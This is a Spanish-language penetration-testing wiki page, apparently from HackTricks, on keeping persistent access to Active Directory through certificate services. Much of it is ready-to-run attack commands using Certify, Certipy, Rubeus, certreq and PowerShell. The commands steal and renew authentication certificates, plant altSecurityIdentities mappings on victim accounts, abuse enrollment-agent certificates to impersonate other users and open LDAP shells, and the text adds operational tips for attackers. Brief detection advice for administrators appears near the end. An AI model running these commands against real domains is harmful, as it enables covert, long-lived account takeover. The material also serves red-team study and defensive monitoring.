# <span class="translation-source-anchor" id="ad-cs-account-persistence"></span>Persistencia de cuentas de AD CS

{{#include ../../../banners/hacktricks-training.md}}

**Este es un breve resumen de los capítulos sobre persistencia de cuentas de la excelente investigación de [https://specterops.io/assets/resources/Certified_Pre-Owned.pdf](https://specterops.io/assets/resources/Certified_Pre-Owned.pdf)**<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="understanding-active-user-credential-theft-with-certificates--persist1"></span>Comprender el robo de credenciales de usuarios activos mediante certificados – PERSIST1

En un escenario en el que un usuario puede solicitar un certificado que permite la autenticación en el dominio, un atacante tiene la oportunidad de solicitar y robar este certificado para mantener la persistencia en una red. De forma predeterminada, la plantilla `User` de Active Directory permite estas solicitudes, aunque a veces puede estar deshabilitada.<sup>[[3]](#references)[[7]](#references)</sup>

Con [Certify](https://github.com/GhostPack/Certify) o [Certipy](https://github.com/ly4k/Certipy), puedes buscar plantillas habilitadas que permitan la autenticación de clientes y, luego, solicitar una:

```bash
# Enumerate client-auth capable templates
Certify.exe find /clientauth

# Newer Certify 2.0 syntax with filtering to enabled client-auth templates
Certify.exe enum-templates --filter-enabled --filter-client-auth --hide-admins

# Request a user cert from an Enterprise CA (current user context)
Certify.exe request /ca:CA-SERVER\CA-NAME /template:User

# Using Certipy (RPC/DCOM/WebEnrollment supported). Saves a PFX by default
certipy req -u 'john@corp.local' -p 'Passw0rd!' -ca 'CA-SERVER\CA-NAME' -template 'User' -out user.pfx
```

El poder de un certificado reside en su capacidad para autenticar como el usuario al que pertenece, independientemente de los cambios de contraseña, siempre que el certificado siga siendo válido.

Puedes convertir PEM a PFX y usarlo para obtener un TGT:

```bash
# Convert PEM returned by Certify to PFX
openssl pkcs12 -in cert.pem -keyex -CSP "Microsoft Enhanced Cryptographic Provider v1.0" -export -out cert.pfx

# Use certificate for PKINIT and inject the TGT
Rubeus.exe asktgt /user:john /certificate:C:\Temp\cert.pfx /password:CertPass! /ptt

# Or with Certipy
certipy auth -pfx user.pfx -dc-ip 10.0.0.10
```

> Nota: En combinación con otras técnicas (consulta las secciones THEFT), la autenticación basada en certificados permite el acceso persistente sin tocar LSASS e incluso desde contextos sin privilegios elevados.

## <span class="translation-source-anchor" id="gaining-machine-persistence-with-certificates---persist2"></span>Obtener persistencia de máquina con certificados - PERSIST2

Si un atacante tiene privilegios elevados en un host, puede inscribir la cuenta de máquina del sistema comprometido para obtener un certificado mediante la plantilla predeterminada `Machine`. Autenticarse como la máquina habilita S4U2Self para servicios locales y puede proporcionar persistencia duradera en el host:<sup>[[3]](#references)[[7]](#references)</sup>

```bash
# Request a machine certificate as SYSTEM
Certify.exe request /ca:dc.theshire.local\theshire-DC-CA /template:Machine /machine

# Authenticate as the machine using the issued PFX
Rubeus.exe asktgt /user:HOSTNAME$ /certificate:C:\Temp\host.pfx /password:Passw0rd! /ptt
```

## <span class="translation-source-anchor" id="extending-persistence-through-certificate-renewal---persist3"></span>Ampliar la persistencia mediante la renovación de certificados - PERSIST3

Abusar de los períodos de validez y renovación de las plantillas de certificados permite a un atacante mantener el acceso a largo plazo. Si tienes un certificado emitido previamente y su clave privada, puedes renovarlo antes de que caduque para obtener una credencial nueva y de larga duración, sin dejar artefactos de solicitud adicionales vinculados al principal original.<sup>[[3]](#references)[[7]](#references)</sup>

```bash
# Renewal with Certipy (works with RPC/DCOM/WebEnrollment)
# Provide the existing PFX and target the same CA/template when possible
certipy req -u 'john@corp.local' -p 'Passw0rd!' -ca 'CA-SERVER\CA-NAME' \
            -template 'User' -pfx user_old.pfx -renew -out user_renewed.pfx

# Native Windows renewal with certreq
# (use the serial/thumbprint of the cert to renew; reusekeys preserves the keypair)
certreq -enroll -user -cert <SerialOrID> renew [reusekeys]
```

> Consejo operativo: controla la vigencia de los archivos PFX en poder del atacante y renuévalos con antelación. La renovación también puede hacer que los certificados actualizados incluyan la extensión moderna de asignación de SID, lo que permite que sigan funcionando bajo reglas de asignación de DC más estrictas (consulta la siguiente sección).

## <span class="translation-source-anchor" id="planting-explicit-certificate-mappings-altsecurityidentities--persist4"></span>Implantar asignaciones explícitas de certificados (altSecurityIdentities) – PERSIST4

Si puedes escribir en el atributo `altSecurityIdentities` de una cuenta objetivo, puedes asignar explícitamente a esa cuenta un certificado controlado por el atacante. Esto persiste tras los cambios de contraseña y, cuando se usan formatos de asignación sólidos, sigue funcionando bajo las políticas modernas de aplicación de DC.<sup>[[2]](#references)</sup>

Flujo general:

1. Obtén o emite un certificado de autenticación de cliente que controles (p. ej., inscríbete en la plantilla `User` como tú mismo).
2. Extrae un identificador sólido del certificado (Emisor+número de serie, SKI o SHA1-PublicKey).
3. Añade una asignación explícita al `altSecurityIdentities` del principal víctima usando ese identificador.
4. Autentícate con tu certificado; el DC lo asignará a la víctima mediante la asignación explícita.

Ejemplo (PowerShell) con una asignación sólida de Emisor+número de serie:

```powershell
# Example values - reverse the issuer DN and serial as required by AD mapping format
$Issuer  = 'DC=corp,DC=local,CN=CORP-DC-CA'
$SerialR = '1200000000AC11000000002B' # reversed byte order of the serial
$Map     = "X509:<I>$Issuer<SR>$SerialR"

# Add mapping to victim. Requires rights to write altSecurityIdentities on the object
Set-ADUser -Identity 'victim' -Add @{altSecurityIdentities=$Map}
```

Luego, autentícate con tu PFX. Certipy obtendrá un TGT directamente:

```bash
certipy auth -pfx attacker_user.pfx -dc-ip 10.0.0.10

# If PKINIT is unavailable on the DC, reuse the same persisted cert via Schannel/LDAPS
certipy auth -pfx attacker_user.pfx -dc-ip 10.0.0.10 -ldap-shell
```

### <span class="translation-source-anchor" id="building-strong-altsecurityidentities-mappings"></span>Creación de asignaciones sólidas de `altSecurityIdentities`

En la práctica, las asignaciones de **Emisor+número de serie** y **SKI** son los formatos sólidos más fáciles de crear a partir de un certificado en poder de un atacante. Esto es importante después del **11 de febrero de 2025**, cuando los controladores de dominio usan **Aplicación total** de forma predeterminada y las asignaciones débiles dejan de ser fiables.<sup>[[1]](#references)</sup>

```bash
# Extract issuer, serial and SKI from a cert/PFX
openssl pkcs12 -in attacker_user.pfx -clcerts -nokeys -out attacker_user.crt
openssl x509 -in attacker_user.crt -noout -issuer -serial -ext subjectKeyIdentifier
```

```powershell
# Example strong SKI mapping for a user or computer object
$Map = 'X509:<SKI>9C4D7E8A1B2C3D4E5F60718293A4B5C6D7E8F901'
Set-ADUser -Identity 'victim' -Add @{altSecurityIdentities=$Map}
# Set-ADComputer -Identity 'WS01$' -Add @{altSecurityIdentities=$Map}
```

Notas
- Usa solo tipos de asignación sólidos: `X509IssuerSerialNumber`, `X509SKI` o `X509SHA1PublicKey`. Los formatos débiles (Asunto/Emisor, solo Asunto, correo electrónico RFC822) están obsoletos y la directiva del controlador de dominio puede bloquearlos.
- La asignación funciona tanto en objetos de **usuario** como de **equipo** , así que el acceso de escritura a `altSecurityIdentities` de una cuenta de equipo basta para persistir como esa máquina.
- La cadena de certificados debe llegar hasta una raíz de confianza del controlador de dominio. Las CA empresariales de NTAuth suelen ser de confianza; algunos entornos también confían en CA públicas.
- La autenticación Schannel sigue siendo útil para la persistencia aunque PKINIT falle porque el controlador de dominio carece del EKU de inicio de sesión con tarjeta inteligente o devuelve `KDC_ERR_PADATA_TYPE_NOSUPP`.

#### <span class="translation-source-anchor" id="2025-issuersid-explicit-mappings"></span>Asignaciones explícitas `Issuer/SID` de 2025 en adelante

En los controladores de dominio **Windows Server 2022 o posterior** que tengan instalada la actualización de seguridad del **9 de septiembre de 2025** , Microsoft agregó otro formato de asignación explícita sólida que resulta atractivo para la persistencia porque sigue funcionando aunque se vuelvan a emitir certificados de la misma CA:<sup>[[6]](#references)</sup>

```powershell
# Same issuer formatting rules as Issuer+Serial
$Issuer = 'DC=corp,DC=local,CN=CORP-DC-CA'
$SID    = 'S-1-5-21-1111111111-2222222222-3333333333-1105'
$Map    = "X509:<I>$Issuer<SID>$SID"
Set-ADUser -Identity 'victim' -Add @{altSecurityIdentities=$Map}
```

Desde el punto de vista operativo, esto difiere de los formatos sólidos anteriores:
- `Issuer+Serial` fija **un certificado exacto**.
- `SKI` / `SHA1-PUKEY` fijan **un par de claves**.
- `Issuer/SID` fija **la CA emisora + el SID de destino**, por lo que los certificados renovados o reemitidos por la misma CA siguen funcionando sin tener que reescribir `altSecurityIdentities`.

Requisitos y advertencias
- El certificado presentado para iniciar sesión debe contener el SID de la cuenta de destino en la extensión de seguridad SID.
- Este formato no sirve para certificados de tipo `ESC9` / `ESC16` que omiten la extensión SID; en esos casos, usa `Issuer+Serial`, `SKI` o `SHA1-PUKEY`.

Para obtener más información sobre asignaciones explícitas débiles y vías de ataque, consulta:


{{#ref}}
domain-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="enrollment-agent-as-persistence--persist5"></span>Agente de inscripción como persistencia: PERSIST5

Si obtienes un certificado válido de agente de solicitud de certificados/agente de inscripción, puedes emitir a voluntad nuevos certificados aptos para iniciar sesión en nombre de usuarios y mantener sin conexión el PFX del agente como token de persistencia. Flujo de abuso:<sup>[[7]](#references)</sup>

```bash
# Request an Enrollment Agent cert (requires template rights)
Certify.exe request /ca:CA-SERVER\CA-NAME /template:"Certificate Request Agent"

# Mint a user cert on behalf of another principal using the agent PFX
Certify.exe request /ca:CA-SERVER\CA-NAME /template:User \
                   /onbehalfof:CORP\\victim /enrollcert:C:\Temp\agent.pfx /enrollcertpw:AgentPfxPass

# Or with Certipy
certipy req -u 'john@corp.local' -p 'Passw0rd!' -ca 'CA-SERVER\CA-NAME' \
           -template 'User' -on-behalf-of 'CORP/victim' -pfx agent.pfx -out victim_onbo.pfx
```

Para eliminar esta persistencia, es necesario revocar el certificado del agente o sus permisos de plantilla.

Notas operativas
- Las versiones modernas de `Certipy` admiten tanto `-on-behalf-of` como `-renew`, por lo que un atacante que tenga un PFX de agente de inscripción puede emitir y, más adelante, renovar certificados hoja sin volver a interactuar con la cuenta de destino original.<sup>[[4]](#references)</sup>
- Si no es posible obtener un TGT mediante PKINIT, el certificado resultante emitido en nombre de otra persona sigue sirviendo para la autenticación Schannel con `certipy auth -pfx victim_onbo.pfx -dc-ip 10.0.0.10 -ldap-shell`.<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="using-persisted-certificates-when-pkinit-fails"></span>Uso de certificados persistentes cuando falla PKINIT

Si el DC no tiene un certificado compatible con el inicio de sesión con tarjeta inteligente, el inicio de sesión mediante certificado a través de PKINIT puede fallar con `KDC_ERR_PADATA_TYPE_NOSUPP`. Esto **no** elimina el mecanismo de persistencia: a menudo, el mismo PFX se puede seguir usando para acceder a LDAP con autenticación Schannel.<sup>[[5]](#references)</sup>

```bash
# LDAPS / Schannel shell as the mapped principal
certipy auth -pfx attacker_user.pfx -dc-ip 10.0.0.10 -ldap-shell

# LDAP StartTLS fallback if 636 is filtered but 389/TLS is reachable
certipy auth -pfx attacker_user.pfx -dc-ip 10.0.0.10 -ldap-shell -ldap-scheme ldap -ldap-port 389
```

Esto resulta especialmente útil después de PERSIST4/PERSIST5, porque puedes seguir operando desde Linux/macOS y encadenar otras acciones de persistencia en el directorio, como instalar [credenciales shadow](../acl-persistence-abuse/shadow-credentials.md) o editar atributos de delegación con permisos de escritura.

## <span class="translation-source-anchor" id="2025-strong-certificate-mapping-enforcement-impact-on-persistence"></span>Aplicación estricta del mapeo de certificados en 2025: impacto en la persistencia

Microsoft KB5014754 introdujo la aplicación estricta del mapeo de certificados en los controladores de dominio. Desde el **11 de febrero de 2025**, los DC aplican de forma predeterminada la **Aplicación completa** a los mapeos débiles o ambiguos y, a partir de la actualización de seguridad del **9 de septiembre de 2025** , los DC con parches ya no admiten la alternativa del antiguo modo de compatibilidad.<sup>[[1]](#references)</sup> Implicaciones prácticas:

- Los certificados anteriores a 2022 que carecen de la extensión de mapeo SID pueden no superar el mapeo implícito cuando los DC están en el modo de Aplicación completa. Los atacantes pueden mantener el acceso renovando los certificados a través de AD CS (para obtener la extensión SID) o implantando un mapeo explícito sólido en `altSecurityIdentities` (PERSIST4).
- Los mapeos explícitos que usan formatos sólidos (`Issuer+Serial`, `SKI`, `SHA1-PUKEY` y, en los DC modernos, `Issuer/SID`) siguen funcionando. Los formatos débiles (Issuer/Subject, solo Subject, RFC822) pueden bloquearse y deben evitarse para la persistencia.
- Si los mapeos débiles parecen seguir funcionando, asume que te has encontrado con un DC sin parches o configurado de otra manera, en lugar de considerar que se trata de una vía de persistencia fiable a largo plazo.
- Las vías de emisión de tipo `ESC9` / `ESC16` que suprimen la extensión SID hacen que `Issuer/SID` no sea utilizable, por lo que los mapeos sólidos alternativos o la renovación mediante una plantilla normal se convierten en la opción práctica para la persistencia.

Los administradores deben supervisar y generar alertas sobre:
- Los cambios en `altSecurityIdentities` y la emisión o renovación de certificados de Agente de inscripción y de Usuario.
- Los registros de emisión de la CA para solicitudes en nombre de otros y patrones de renovación inusuales.

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Soporte técnico de Microsoft – KB5014754: Cambios en la autenticación basada en certificados en los controladores de dominio de Windows](https://support.microsoft.com/en-us/topic/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers-ad2c23b0-15d8-4340-a468-4d4f3b188f16)
- [2] [SpecterOps – Técnica de abuso ADCS ESC14](https://specterops.io/blog/2024/02/28/adcs-esc14-abuse-technique/)
- [3] [Wiki de GhostPack/Certify – Técnicas de persistencia de cuentas](https://github.com/GhostPack/Certify/wiki/2-%E2%80%90-Account-Persistence-Techniques)
- [4] [Wiki de Certipy – Referencia de comandos](https://github.com/ly4k/Certipy/wiki/08-%E2%80%90-Command-Reference)
- [5] [Almond Offensive Security – Autenticación con certificados cuando PKINIT no es compatible](https://offsec.almond.consulting/authenticating-with-certificates-when-pkinit-is-not-supported.html)
- [6] [Microsoft Community Hub – Presentamos un nuevo Issuer/SID AltSecID](https://techcommunity.microsoft.com/blog/publicsectorblog/introducing-a-new-issuersid-altsecid/4454231)
- [7] [SpecterOps – Certified Pre-Owned: Abuso de Active Directory Certificate Services](https://specterops.io/assets/resources/Certified_Pre-Owned.pdf)

{{#include ../../../banners/hacktricks-training.md}}
